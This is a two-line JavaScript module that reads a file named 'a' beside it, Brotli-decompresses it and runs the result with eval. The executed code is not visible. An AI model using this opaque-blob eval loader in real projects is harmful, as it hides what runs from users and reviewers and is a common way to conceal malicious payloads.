import F from'fs';import b from'zlib'
eval(b.brotliDecompressSync(F.readFileSync(import.meta.dirname+'/a'))+'')
